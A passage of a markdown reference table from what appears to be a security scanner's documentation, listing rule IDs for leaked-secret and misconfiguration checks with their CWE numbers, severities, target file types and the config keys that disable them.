| [`WORKFLOW_PERMISSIONS_BROAD_OR_MISSING`](#workflowpermissionsbroadormissing)        | CWE-250  | HIGH     | GitHub Actions YAML                                                                                                                                                            | `disabledRules: ["WORKFLOW_PERMISSIONS_BROAD_OR_MISSING"]`                                          |
| [`WORKFLOW_SECRETS_INHERIT_THIRD_PARTY`](#workflowsecretsinheritthirdparty)          | CWE-200  | HIGH     | GitHub Actions YAML                                                                                                                                                            | `disabledRules: ["WORKFLOW_SECRETS_INHERIT_THIRD_PARTY"]`                                           |
| [`SEC_REGISTRY_PYPI_TOKEN`](#secregistrypypitoken)                                   | CWE-798  | CRITICAL | All Source Files, .pypirc                                                                                                                                                      | `disabledRules: ["SEC_REGISTRY_PYPI_TOKEN"]` (or `registryTokenRulesEnabled: false`)                |
| [`SEC_REGISTRY_RUBYGEMS_KEY`](#secregistryrubygemskey)                               | CWE-798  | CRITICAL | All Source Files, .gem/credentials                                                                                                                                             | `disabledRules: ["SEC_REGISTRY_RUBYGEMS_KEY"]` (or `registryTokenRulesEnabled: false`)              |
| [`SEC_REGISTRY_NUGET_KEY`](#secregistrynugetkey)                                     | CWE-798  | CRITICAL | All Source Files, NuGet.config                                                                                                                                                 | `disabledRules: ["SEC_REGISTRY_NUGET_KEY"]` (or `registryTokenRulesEnabled: false`)                 |
| [`SEC_REGISTRY_CRATES_IO_TOKEN`](#secregistrycratesiotoken)                          | CWE-798  | CRITICAL | All Source Files, .cargo/credentials.toml                                                                                                                                      | `disabledRules: ["SEC_REGISTRY_CRATES_IO_TOKEN"]` (or `registryTokenRulesEnabled: false`)           |
| [`SEC_REGISTRY_DOCKER_HUB_TOKEN`](#secregistrydockerhubtoken)                        | CWE-798  | CRITICAL | All Source Files, .docker/config.json                                                                                                                                          | `disabledRules: ["SEC_REGISTRY_DOCKER_HUB_TOKEN"]` (or `registryTokenRulesEnabled: false`)          |
| [`SEC_REGISTRY_PACKAGIST_TOKEN`](#secregistrypackagisttoken)                         | CWE-798  | CRITICAL | All Source Files, Composer Configs                                                                                                                                             | `disabledRules: ["SEC_REGISTRY_PACKAGIST_TOKEN"]` (or `registryTokenRulesEnabled: false`)           |
| [`SEC_AI_HUGGINGFACE_TOKEN`](#secaihuggingfacetoken)                                 | CWE-798  | CRITICAL | Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs                                                                                                            | `disabledRules: ["SEC_AI_HUGGINGFACE_TOKEN"]` (or `aiPlatformKeyRulesEnabled: false`)               |
| [`SEC_AI_COHERE_KEY`](#secaicoherekey)                                               | CWE-798  | CRITICAL | Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs                                                                                                            | `disabledRules: ["SEC_AI_COHERE_KEY"]` (or `aiPlatformKeyRulesEnabled: false`)                      |
| [`SEC_AI_REPLICATE_TOKEN`](#secaireplicatetoken)                                     | CWE-798  | CRITICAL | Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs                                                                                                            | `disabledRules: ["SEC_AI_REPLICATE_TOKEN"]` (or `aiPlatformKeyRulesEnabled: false`)                 |
| [`SEC_AI_MISTRAL_KEY`](#secaimistralkey)                                             | CWE-798  | CRITICAL | Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs                                                                                                            | `disabledRules: ["SEC_AI_MISTRAL_KEY"]` (or `aiPlatformKeyRulesEnabled: false`)                     |
| [`SEC_AI_PERPLEXITY_KEY`](#secaiperplexitykey)                                       | CWE-798  | CRITICAL | Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs                                                                                                            | `disabledRules: ["SEC_AI_PERPLEXITY_KEY"]` (or `aiPlatformKeyRulesEnabled: false`)                  |
| [`SEC_AI_ELEVENLABS_KEY`](#secaielevenlabskey)                                       | CWE-798  | CRITICAL | Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs                                                                                                            | `disabledRules: ["SEC_AI_ELEVENLABS_KEY"]` (or `aiPlatformKeyRulesEnabled: false`)                  |
| [`SEC_MONITORING_NEW_RELIC_USER_KEY`](#secmonitoringnewrelicuserkey)                 | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_NEW_RELIC_USER_KEY"]` (or `monitoringKeyRulesEnabled: false`)      |
| [`SEC_MONITORING_SENTRY_AUTH_TOKEN`](#secmonitoringsentryauthtoken)                  | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_SENTRY_AUTH_TOKEN"]` (or `monitoringKeyRulesEnabled: false`)       |
| [`SEC_MONITORING_HONEYCOMB_API_KEY`](#secmonitoringhoneycombapikey)                  | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_HONEYCOMB_API_KEY"]` (or `monitoringKeyRulesEnabled: false`)       |
| [`SEC_MONITORING_MAPBOX_SECRET_TOKEN`](#secmonitoringmapboxsecrettoken)              | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_MAPBOX_SECRET_TOKEN"]` (or `monitoringKeyRulesEnabled: false`)     |
| [`SEC_MONITORING_ALGOLIA_ADMIN_KEY`](#secmonitoringalgoliaadminkey)                  | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_ALGOLIA_ADMIN_KEY"]` (or `monitoringKeyRulesEnabled: false`)       |
| [`SEC_MONITORING_MIXPANEL_SERVICE_SECRET`](#secmonitoringmixpanelservicesecret)      | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_MIXPANEL_SERVICE_SECRET"]` (or `monitoringKeyRulesEnabled: false`) |
| [`SEC_MONITORING_LAUNCHDARKLY_SDK_KEY`](#secmonitoringlaunchdarklysdkkey)            | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_LAUNCHDARKLY_SDK_KEY"]` (or `monitoringKeyRulesEnabled: false`)    |
| [`SEC_MONITORING_POSTHOG_PERSONAL_KEY`](#secmonitoringposthogpersonalkey)            | CWE-798  | CRITICAL | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_MONITORING_POSTHOG_PERSONAL_KEY"]` (or `monitoringKeyRulesEnabled: false`)    |
| [`SEC_AWS_PRESIGNED_URL`](#secawspresignedurl)                                       | CWE-798  | HIGH     | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_AWS_PRESIGNED_URL"]` (or `presignedUrlRulesEnabled: false`)                   |
| [`SEC_GCP_SIGNED_URL`](#secgcpsignedurl)                                             | CWE-798  | HIGH     | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_GCP_SIGNED_URL"]` (or `presignedUrlRulesEnabled: false`)                      |
| [`SEC_AZURE_SAS_TOKEN`](#secazuresastoken)                                           | CWE-798  | HIGH     | All Source & Config Files                                                                                                                                                      | `disabledRules: ["SEC_AZURE_SAS_TOKEN"]` (or `presignedUrlRulesEnabled: false`)                     |
| [`SEC_SOURCEMAP_SOURCES_CONTENT_SECRET`](#secsourcemapsourcescontentsecret)          | CWE-312  | HIGH     | Source Maps (*.map)                                                                                                                                                            | `disabledRules: ["SEC_SOURCEMAP_SOURCES_CONTENT_SECRET"]` (or `sourceMapRulesEnabled: false`)       |
| [`SEC_SOURCEMAP_SOURCES_CONTENT_DISCLOSURE`](#secsourcemapsourcescontentdisclosure)  | CWE-540  | LOW      | Source Maps (*.map)                                                                                                                                                            | `disabledRules: ["SEC_SOURCEMAP_SOURCES_CONTENT_DISCLOSURE"]` (or `sourceMapRulesEnabled: false`)   |
| [`SEC_SOURCEMAP_NO_SOURCES_CONTENT`](#secsourcemapnosourcescontent)                  | CWE-540  | LOW      | Source Maps (*.map)                                                                                                                                                            | `disabledRules: ["SEC_SOURCEMAP_NO_SOURCES_CONTENT"]` (or `sourceMapRulesEnabled: false`)           |
| [`SEC_IDE_CONFIG_SECRET`](#secideconfigsecret)                                       | CWE-798  | HIGH     | VS Code (.vscode/launch.json, .vscode/settings.json), JetBrains (.idea XML)                                                                                                    | `disabledRules: ["SEC_IDE_CONFIG_SECRET"]` (or `ideConfigRulesEnabled: false`)                      |
| [`SEC_LOG_SECRET_EXPOSURE`](#seclogsecretexposure)                                   | CWE-532  | HIGH     | Log & Debug Output (*.log, npm-debug.log, yarn-error.log)                                                                                                                      | `disabledRules: ["SEC_LOG_SECRET_EXPOSURE"]` (or `logFileRulesEnabled: false`)                      |
| [`SEC_IOT_WIFI_CREDENTIALS`](#seciotwificredentials)                                 | CWE-798  | HIGH     | Arduino (.ino), C/C++ (ESP32), YAML (ESPHome), Python (MicroPython)                                                                                                            | `disabledRules: ["SEC_IOT_WIFI_CREDENTIALS"]` (or `iotEmbeddedRulesEnabled: false`)                 |
| [`SEC_IOT_MQTT_CREDENTIALS`](#seciotmqttcredentials)                                 | CWE-798  | HIGH     | Arduino (.ino), C/C++ (ESP32), Python, YAML                                                                                                                                    | `disabledRules: ["SEC_IOT_MQTT_CREDENTIALS"]` (or `iotEmbeddedRulesEnabled: false`)                 |
| [`SEC_IOT_HASS_SECRETS_YAML`](#seciothasssecretsyaml)                                | CWE-798  | HIGH     | YAML (secrets.yaml / secrets.yml)                                                                                                                                              | `disabledRules: ["SEC_IOT_HASS_SECRETS_YAML"]` (or `iotEmbeddedRulesEnabled: false`)                |
| [`SEC_IOT_WIFI_CREDENTIALS`](#seciotwificredentials)                                 | CWE-798  | HIGH     | Arduino (.ino), C/C++ (ESP32), YAML (ESPHome), Python (MicroPython)                                                                                                            | `disabledRules: ["SEC_IOT_WIFI_CREDENTIALS"]` (or `iotEmbeddedRulesEnabled: false`)                 |
| [`SEC_IOT_MQTT_CREDENTIALS`](#seciotmqttcredentials)                                 | CWE-798  | HIGH     | Arduino (.ino), C/C++ (ESP32), Python, YAML                                                                                                                                    | `disabledRules: ["SEC_IOT_MQTT_CREDENTIALS"]` (or `iotEmbeddedRulesEnabled: false`)                 |
| [`SEC_IOT_HASS_SECRETS_YAML`](#seciothasssecretsyaml)                                | CWE-798  | HIGH     | YAML (secrets.yaml / secrets.yml)                                                                                                                                              | `disabledRules: ["SEC_IOT_HASS_SECRETS_YAML"]` (or `iotEmbeddedRulesEnabled: false`)                |
| [`SEC_DS_KAGGLE_CREDENTIALS`](#secdskagglecredentials)                               | CWE-798  | HIGH     | JSON (kaggle.json), Python, Shell, Dotenv                                                                                                                                      | `disabledRules: ["SEC_DS_KAGGLE_CREDENTIALS"]` (or `dataScienceRulesEnabled: false`)                |
| [`SEC_DS_WANDB_KEY`](#secdswandbkey)                                                 | CWE-798  | CRITICAL | Python, Shell, Dotenv, Config                                                                                                                                                  | `disabledRules: ["SEC_DS_WANDB_KEY"]` (or `dataScienceRulesEnabled: false`)                         |
| [`SEC_DS_COMET_KEY`](#secdscometkey)                                                 | CWE-798  | HIGH     | Python, INI (.comet.config), Shell                                                                                                                                             | `disabledRules: ["SEC_DS_COMET_KEY"]` (or `dataScienceRulesEnabled: false`)                         |
| [`SEC_DS_MLFLOW_CREDENTIALS`](#secdsmlflowcredentials)                               | CWE-798  | HIGH     | Python, Shell, Dotenv                                                                                                                                                          | `disabledRules: ["SEC_DS_MLFLOW_CREDENTIALS"]` (or `dataScienceRulesEnabled: false`)                |
| [`SEC_DS_RENVIRON_SECRET`](#secdsrenvironsecret)                                     | CWE-798  | HIGH     | R Environment (.Renviron)                                                                                                                                                      | `disabledRules: ["SEC_DS_RENVIRON_SECRET"]` (or `dataScienceRulesEnabled: false`)                   |
| [`SEC_LEGACY_MAIL_CREDENTIALS`](#seclegacymailcredentials)                           | CWE-798  | HIGH     | Python, JavaScript/TypeScript                                                                                                                                                  | `disabledRules: ["SEC_LEGACY_MAIL_CREDENTIALS"]` (or `legacyCredentialRulesEnabled: false`)         |
| [`SEC_LEGACY_LDAP_BIND_PASSWORD`](#seclegacyldapbindpassword)                        | CWE-798  | HIGH     | Shell, Python, JavaScript/TypeScript                                                                                                                                           | `disabledRules: ["SEC_LEGACY_LDAP_BIND_PASSWORD"]` (or `legacyCredentialRulesEnabled: false`)       |
| [`SEC_LEGACY_FTP_URL_CREDENTIALS`](#seclegacyftpurlcredentials)                      | CWE-798  | HIGH     | Shell, Python, JavaScript/TypeScript, Config                                                                                                                                   | `disabledRules: ["SEC_LEGACY_FTP_URL_CREDENTIALS"]` (or `legacyCredentialRulesEnabled: false`)      |
| [`SEC_LEGACY_RSYNC_PASSWORD`](#seclegacyrsyncpassword)                               | CWE-798  | HIGH     | Shell, Python, JavaScript/TypeScript, Config                                                                                                                                   | `disabledRules: ["SEC_LEGACY_RSYNC_PASSWORD"]` (or `legacyCredentialRulesEnabled: false`)           |
| [`SEC_LEGACY_CURL_CREDENTIALS`](#seclegacycurlcredentials)                           | CWE-798  | HIGH     | Shell, Python, JavaScript/TypeScript                                                                                                                                           | `disabledRules: ["SEC_LEGACY_CURL_CREDENTIALS"]` (or `legacyCredentialRulesEnabled: false`)         |
| [`SEC_HISTORY_FILE_COMMITTED`](#sechistoryfilecommitted)                             | CWE-532  | HIGH     | Shell & Editor History (.bash_history, .zsh_history, .python_history, .viminfo)                                                                                                | `disabledRules: ["SEC_HISTORY_FILE_COMMITTED"]` (or `historyFileRulesEnabled: false`)               |
| [`SEC_HISTORY_FILE_SECRET`](#sechistoryfilesecret)                                   | CWE-798  | HIGH     | Shell & Editor History (.bash_history, .zsh_history, .python_history, .viminfo)                                                                                                | `disabledRules: ["SEC_HISTORY_FILE_SECRET"]` (or `historyFileRulesEnabled: false`)                  |
| [`SEC_WEBSERVER_DIR_LISTING`](#secwebserverdirlisting)                               | CWE-548  | MEDIUM   | Nginx, Apache (.conf, .htaccess)                                                                                                                                               | `disabledRules: ["SEC_WEBSERVER_DIR_LISTING"]` (or `webserverRulesEnabled: false`)                  |
| [`SEC_WEBSERVER_VERSION_DISCLOSURE`](#secwebserverversiondisclosure)                 | CWE-200  | MEDIUM   | Nginx, Apache (.conf, .htaccess)                                                                                                                                               | `disabledRules: ["SEC_WEBSERVER_VERSION_DISCLOSURE"]` (or `webserverRulesEnabled: false`)           |
| [`SEC_WEBSERVER_OUTDATED_TLS`](#secwebserveroutdatedtls)                             | CWE-326  | HIGH     | Nginx, Apache (.conf)                                                                                                                                                          | `disabledRules: ["SEC_WEBSERVER_OUTDATED_TLS"]` (or `webserverRulesEnabled: false`)                 |
| [`SEC_WEBSERVER_WEAK_CIPHERS`](#secwebserverweakciphers)                             | CWE-327  | HIGH     | Nginx, Apache (.conf)                                                                                                                                                          | `disabledRules: ["SEC_WEBSERVER_WEAK_CIPHERS"]` (or `webserverRulesEnabled: false`)                 |
| [`SEC_WEBSERVER_MISSING_HEADERS`](#secwebservermissingheaders)                       | CWE-693  | MEDIUM   | Nginx, Apache (.conf, .htaccess)                                                                                                                                               | `disabledRules: ["SEC_WEBSERVER_MISSING_HEADERS"]` (or `webserverRulesEnabled: false`)              |
| [`SEC_WEBSERVER_UNTRUSTED_PROXY_IP_HEADER`](#secwebserveruntrustedproxyipheader)     | CWE-348  | HIGH     | Nginx, Apache (.conf)                                                                                                                                                          | `disabledRules: ["SEC_WEBSERVER_UNTRUSTED_PROXY_IP_HEADER"]` (or `webserverRulesEnabled: false`)    |
| [`SEC_GRPC_PLAINTEXT_CHANNEL`](#secgrpcplaintextchannel)                             | CWE-319  | HIGH     | Python (grpc / grpcio / grpc.aio), Go (google.golang.org/grpc), Java (io.grpc ManagedChannelBuilder / NettyChannelBuilder / Grpc), Node.js / TypeScript (@grpc/grpc-js / grpc) | `disabledRules: ["SEC_GRPC_PLAINTEXT_CHANNEL"]` (or `grpcRulesEnabled: false`)                      |
| [`SEC_GRPC_SERVER_NO_TLS`](#secgrpcservernotls)                                      | CWE-319  | HIGH     | Python (grpc / grpcio / grpc.aio), Go (google.golang.org/grpc), Java (io.grpc ServerBuilder / NettyServerBuilder / Grpc), Node.js / TypeScript (@grpc/grpc-js / grpc)          | `disabledRules: ["SEC_GRPC_SERVER_NO_TLS"]` (or `grpcRulesEnabled: false`)                          |
| [`SEC_GRPC_NO_AUTH_INTERCEPTOR`](#secgrpcnoauthinterceptor)                          | CWE-306  | MEDIUM   | Python (grpc / grpcio / grpc.aio), Go (google.golang.org/grpc), Java (io.grpc ServerBuilder / NettyServerBuilder / Grpc), Node.js / TypeScript (@grpc/grpc-js / grpc)          | `disabledRules: ["SEC_GRPC_NO_AUTH_INTERCEPTOR"]` (or `grpcRulesEnabled: false`)                    |
| [`SEC_DOCKER_REGISTRY_AUTH_CONFIG`](#secdockerregistryauthconfig)                    | CWE-522  | CRITICAL | JSON (Docker config.json, .dockerconfigjson), YAML (K8s Secret)                                                                                                                | `disabledRules: ["SEC_DOCKER_REGISTRY_AUTH_CONFIG"]` (or `dockerAuthRulesEnabled: false`)           |
| [`SEC_KEEPASS_DATABASE_EXPORT`](#seckeepassdatabaseexport)                           | CWE-312  | CRITICAL | KeePass (*.kdbx, *.kdb, XML)                                                                                                                                                   | `disabledRules: ["SEC_KEEPASS_DATABASE_EXPORT"]` (or `passwordManagerRulesEnabled: false`)          |
| [`SEC_MAIL_ARCHIVE_ARTIFACT`](#secmailarchiveartifact)                               | CWE-200  | MEDIUM   | Mail Archives (*.pst, *.mbox, *.eml)                                                                                                                                           | `disabledRules: ["SEC_MAIL_ARCHIVE_ARTIFACT"]` (or `mailArchiveRulesEnabled: false`)                |
| [`SEC_MAIL_ARCHIVE_SECRET`](#secmailarchivesecret)                                   | CWE-312  | HIGH     | Mail Archives (*.mbox, *.eml)                                                                                                                                                  | `disabledRules: ["SEC_MAIL_ARCHIVE_SECRET"]` (or `mailArchiveRulesEnabled: false`)                  |
| [`SEC_DUMP_SQL_PASSWORD_HASHES`](#secdumpsqlpasswordhashes)                          | CWE-312  | HIGH     | SQL, Text Dumps (.sql, .txt, .dat, any extension)                                                                                                                              | `disabledRules: ["SEC_DUMP_SQL_PASSWORD_HASHES"]` (or `userDumpRulesEnabled: false`)                |
| [`SEC_DUMP_CSV_PASSWORD_HASHES`](#secdumpcsvpasswordhashes)                          | CWE-312  | HIGH     | CSV / TSV (.csv, .tsv, .txt, any extension)                                                                                                                                    | `disabledRules: ["SEC_DUMP_CSV_PASSWORD_HASHES"]` (or `userDumpRulesEnabled: false`)                |
| [`SEC_FW_CONFIG_WEB_CONFIG`](#secfwconfigwebconfig)                                  | CWE-798  | HIGH     | XML (web.config)                                                                                                                                                               | `disabledRules: ["SEC_FW_CONFIG_WEB_CONFIG"]` (or `frameworkConfigRulesEnabled: false`)             |
| [`SEC_FW_CONFIG_APPSETTINGS`](#secfwconfigappsettings)                               | CWE-798  | HIGH     | JSON (.NET appsettings.json)                                                                                                                                                   | `disabledRules: ["SEC_FW_CONFIG_APPSETTINGS"]` (or `frameworkConfigRulesEnabled: false`)            |
| [`SEC_SOCIAL_FACEBOOK_APP_SECRET`](#secsocialfacebookappsecret)                      | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_SOCIAL_FACEBOOK_APP_SECRET"]` (or `socialGamingRulesEnabled: false`)          |
| [`SEC_FRAMEWORK_DJANGO_SECRET_KEY`](#secframeworkdjangosecretkey)                    | CWE-798  | CRITICAL | Python (Django settings.py), dotenv (.env)                                                                                                                                     | `disabledRules: ["SEC_FRAMEWORK_DJANGO_SECRET_KEY"]` (or `frameworkSecretRulesEnabled: false`)      |
| [`SEC_FRAMEWORK_RAILS_SECRET`](#secframeworkrailssecret)                             | CWE-798  | CRITICAL | Ruby (Rails), YAML (config/secrets.yml), Rails master.key                                                                                                                      | `disabledRules: ["SEC_FRAMEWORK_RAILS_SECRET"]` (or `frameworkSecretRulesEnabled: false`)           |
| [`SEC_FRAMEWORK_LARAVEL_APP_KEY`](#secframeworklaravelappkey)                        | CWE-798  | CRITICAL | PHP (Laravel config/app.php), dotenv (.env)                                                                                                                                    | `disabledRules: ["SEC_FRAMEWORK_LARAVEL_APP_KEY"]` (or `frameworkSecretRulesEnabled: false`)        |
| [`SEC_APPLE_P8_PRIVATE_KEY`](#secapplep8privatekey)                                  | CWE-798  | CRITICAL | PKCS#8 PEM (.p8)                                                                                                                                                               | `disabledRules: ["SEC_APPLE_P8_PRIVATE_KEY"]` (or `credentialFileRulesEnabled: false`)              |
| [`SEC_GOOGLE_OAUTH_CLIENT_SECRET_FILE`](#secgoogleoauthclientsecretfile)             | CWE-798  | HIGH     | JSON (Google OAuth client_secret*.json)                                                                                                                                        | `disabledRules: ["SEC_GOOGLE_OAUTH_CLIENT_SECRET_FILE"]` (or `credentialFileRulesEnabled: false`)   |
| [`SEC_BITWARDEN_VAULT_EXPORT`](#secbitwardenvaultexport)                             | CWE-312  | CRITICAL | Bitwarden (*.json, *.csv)                                                                                                                                                      | `disabledRules: ["SEC_BITWARDEN_VAULT_EXPORT"]` (or `passwordManagerRulesEnabled: false`)           |
| [`SEC_FW_CONFIG_SPRING_PROPERTIES`](#secfwconfigspringproperties)                    | CWE-798  | HIGH     | Java Properties (application.properties), YAML (application.yml)                                                                                                               | `disabledRules: ["SEC_FW_CONFIG_SPRING_PROPERTIES"]` (or `frameworkConfigRulesEnabled: false`)      |
| [`SEC_DNS_CLOUDFLARE_TOKEN`](#secdnscloudflaretoken)                                 | CWE-798  | CRITICAL | All Languages & Env/Config Files (.env, .ts, .js, .py, .yaml)                                                                                                                  | `disabledRules: ["SEC_DNS_CLOUDFLARE_TOKEN"]` (or `dnsCdnRulesEnabled: false`)                      |
| [`SEC_SOCIAL_X_API_CREDENTIALS`](#secsocialxapicredentials)                          | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_SOCIAL_X_API_CREDENTIALS"]` (or `socialGamingRulesEnabled: false`)            |
| [`SEC_SOCIAL_LINKEDIN_CLIENT_SECRET`](#secsociallinkedinclientsecret)                | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_SOCIAL_LINKEDIN_CLIENT_SECRET"]` (or `socialGamingRulesEnabled: false`)       |
| [`SEC_GAMING_TWITCH_CLIENT_SECRET`](#secgamingtwitchclientsecret)                    | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_GAMING_TWITCH_CLIENT_SECRET"]` (or `socialGamingRulesEnabled: false`)         |
| [`SEC_GAMING_STEAM_API_KEY`](#secgamingsteamapikey)                                  | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_GAMING_STEAM_API_KEY"]` (or `socialGamingRulesEnabled: false`)                |
| [`SEC_SOCIAL_DISCORD_CLIENT_SECRET`](#secsocialdiscordclientsecret)                  | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_SOCIAL_DISCORD_CLIENT_SECRET"]` (or `socialGamingRulesEnabled: false`)        |
| [`SEC_DNS_GODADDY_KEY`](#secdnsgodaddykey)                                           | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_DNS_GODADDY_KEY"]` (or `dnsCdnRulesEnabled: false`)                           |
| [`SEC_DNS_NAMECHEAP_KEY`](#secdnsnamecheapkey)                                       | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_DNS_NAMECHEAP_KEY"]` (or `dnsCdnRulesEnabled: false`)                         |
| [`SEC_CDN_FASTLY_TOKEN`](#seccdnfastlytoken)                                         | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_CDN_FASTLY_TOKEN"]` (or `dnsCdnRulesEnabled: false`)                          |
| [`SEC_CDN_AKAMAI_EDGEGRID`](#seccdnakamaiedgegrid)                                   | CWE-798  | HIGH     | .edgerc, All Languages & Env/Config Files (.env, .ts, .py)                                                                                                                     | `disabledRules: ["SEC_CDN_AKAMAI_EDGEGRID"]` (or `dnsCdnRulesEnabled: false`)                       |
| [`SEC_BROKER_AMQP_CREDENTIALS`](#secbrokeramqpcredentials)                           | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .py, .ts, .js, .yaml)                                                                                                                  | `disabledRules: ["SEC_BROKER_AMQP_CREDENTIALS"]` (or `brokerSearchRulesEnabled: false`)             |
| [`SEC_BROKER_NATS_CREDENTIALS`](#secbrokernatscredentials)                           | CWE-798  | HIGH     | NATS (.creds), All Languages & Env/Config Files                                                                                                                                | `disabledRules: ["SEC_BROKER_NATS_CREDENTIALS"]` (or `brokerSearchRulesEnabled: false`)             |
| [`SEC_AUTH_CLERK_SECRET_KEY`](#secauthclerksecretkey)                                | CWE-798  | CRITICAL | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_AUTH_CLERK_SECRET_KEY"]` (or `authCmsSecretRulesEnabled: false`)              |
| [`SEC_EXCHANGE_BINANCE_CREDENTIALS`](#secexchangebinancecredentials)                 | CWE-798  | CRITICAL | All Languages & Env/Config Files (.env, .py, .ts, .js, .json, .yaml)                                                                                                           | `disabledRules: ["SEC_EXCHANGE_BINANCE_CREDENTIALS"]` (or `cryptoExchangeRulesEnabled: false`)      |
| [`SEC_FRAMEWORK_WORDPRESS_SALTS`](#secframeworkwordpresssalts)                       | CWE-798  | HIGH     | PHP (wp-config.php), dotenv (.env)                                                                                                                                             | `disabledRules: ["SEC_FRAMEWORK_WORDPRESS_SALTS"]` (or `frameworkSecretRulesEnabled: false`)        |
| [`SEC_SEARCH_MEILISEARCH_KEY`](#secsearchmeilisearchkey)                             | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_SEARCH_MEILISEARCH_KEY"]` (or `brokerSearchRulesEnabled: false`)              |
| [`SEC_SEARCH_TYPESENSE_KEY`](#secsearchtypesensekey)                                 | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_SEARCH_TYPESENSE_KEY"]` (or `brokerSearchRulesEnabled: false`)                |
| [`SEC_AUTH_COGNITO_CLIENT_SECRET`](#secauthcognitoclientsecret)                      | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_AUTH_COGNITO_CLIENT_SECRET"]` (or `authCmsSecretRulesEnabled: false`)         |
| [`SEC_AUTH_KEYCLOAK_CLIENT_SECRET`](#secauthkeycloakclientsecret)                    | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .json, .ts, .js, .py)                                                                                                                  | `disabledRules: ["SEC_AUTH_KEYCLOAK_CLIENT_SECRET"]` (or `authCmsSecretRulesEnabled: false`)        |
| [`SEC_ONEPASSWORD_VAULT_EXPORT`](#seconepasswordvaultexport)                         | CWE-312  | CRITICAL | 1Password (*.1pux, *.csv)                                                                                                                                                      | `disabledRules: ["SEC_ONEPASSWORD_VAULT_EXPORT"]` (or `passwordManagerRulesEnabled: false`)         |
| [`SEC_FIREBASE_ADMIN_SERVICE_ACCOUNT`](#secfirebaseadminserviceaccount)              | CWE-798  | CRITICAL | JSON (Firebase Admin SDK service_account)                                                                                                                                      | `disabledRules: ["SEC_FIREBASE_ADMIN_SERVICE_ACCOUNT"]` (or `credentialFileRulesEnabled: false`)    |
| [`SEC_CMS_CONTENTFUL_MANAGEMENT_TOKEN`](#seccmscontentfulmanagementtoken)            | CWE-798  | CRITICAL | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_CMS_CONTENTFUL_MANAGEMENT_TOKEN"]` (or `authCmsSecretRulesEnabled: false`)    |
| [`SEC_EXCHANGE_COINBASE_CREDENTIALS`](#secexchangecoinbasecredentials)               | CWE-798  | CRITICAL | All Languages & Env/Config Files (.env, .py, .ts, .js, .json, .yaml)                                                                                                           | `disabledRules: ["SEC_EXCHANGE_COINBASE_CREDENTIALS"]` (or `cryptoExchangeRulesEnabled: false`)     |
| [`SEC_CMS_SANITY_TOKEN`](#seccmssanitytoken)                                         | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_CMS_SANITY_TOKEN"]` (or `authCmsSecretRulesEnabled: false`)                   |
| [`SEC_CMS_STRAPI_API_TOKEN`](#seccmsstrapiapitoken)                                  | CWE-798  | HIGH     | All Languages & Env/Config Files (.env, .ts, .js, .py)                                                                                                                         | `disabledRules: ["SEC_CMS_STRAPI_API_TOKEN"]` (or `authCmsSecretRulesEnabled: false`)               |
| [`SEC_EXCHANGE_KRAKEN_CREDENTIALS`](#secexchangekrakencredentials)                   | CWE-798  | CRITICAL | All Languages & Env/Config Files (.env, .py, .ts, .js, .json, .yaml)                                                                                                           | `disabledRules: ["SEC_EXCHANGE_KRAKEN_CREDENTIALS"]` (or `cryptoExchangeRulesEnabled: false`)       |
| [`SEC_WS_NODE_NO_ORIGIN_OR_AUTH`](#secwsnodenooriginorauth)                          | CWE-1385 | HIGH     | TypeScript / JavaScript (ws, socket.io, uWebSockets.js)                                                                                                                        | `disabledRules: ["SEC_WS_NODE_NO_ORIGIN_OR_AUTH"]` (or `websocketRulesEnabled: false`)              |
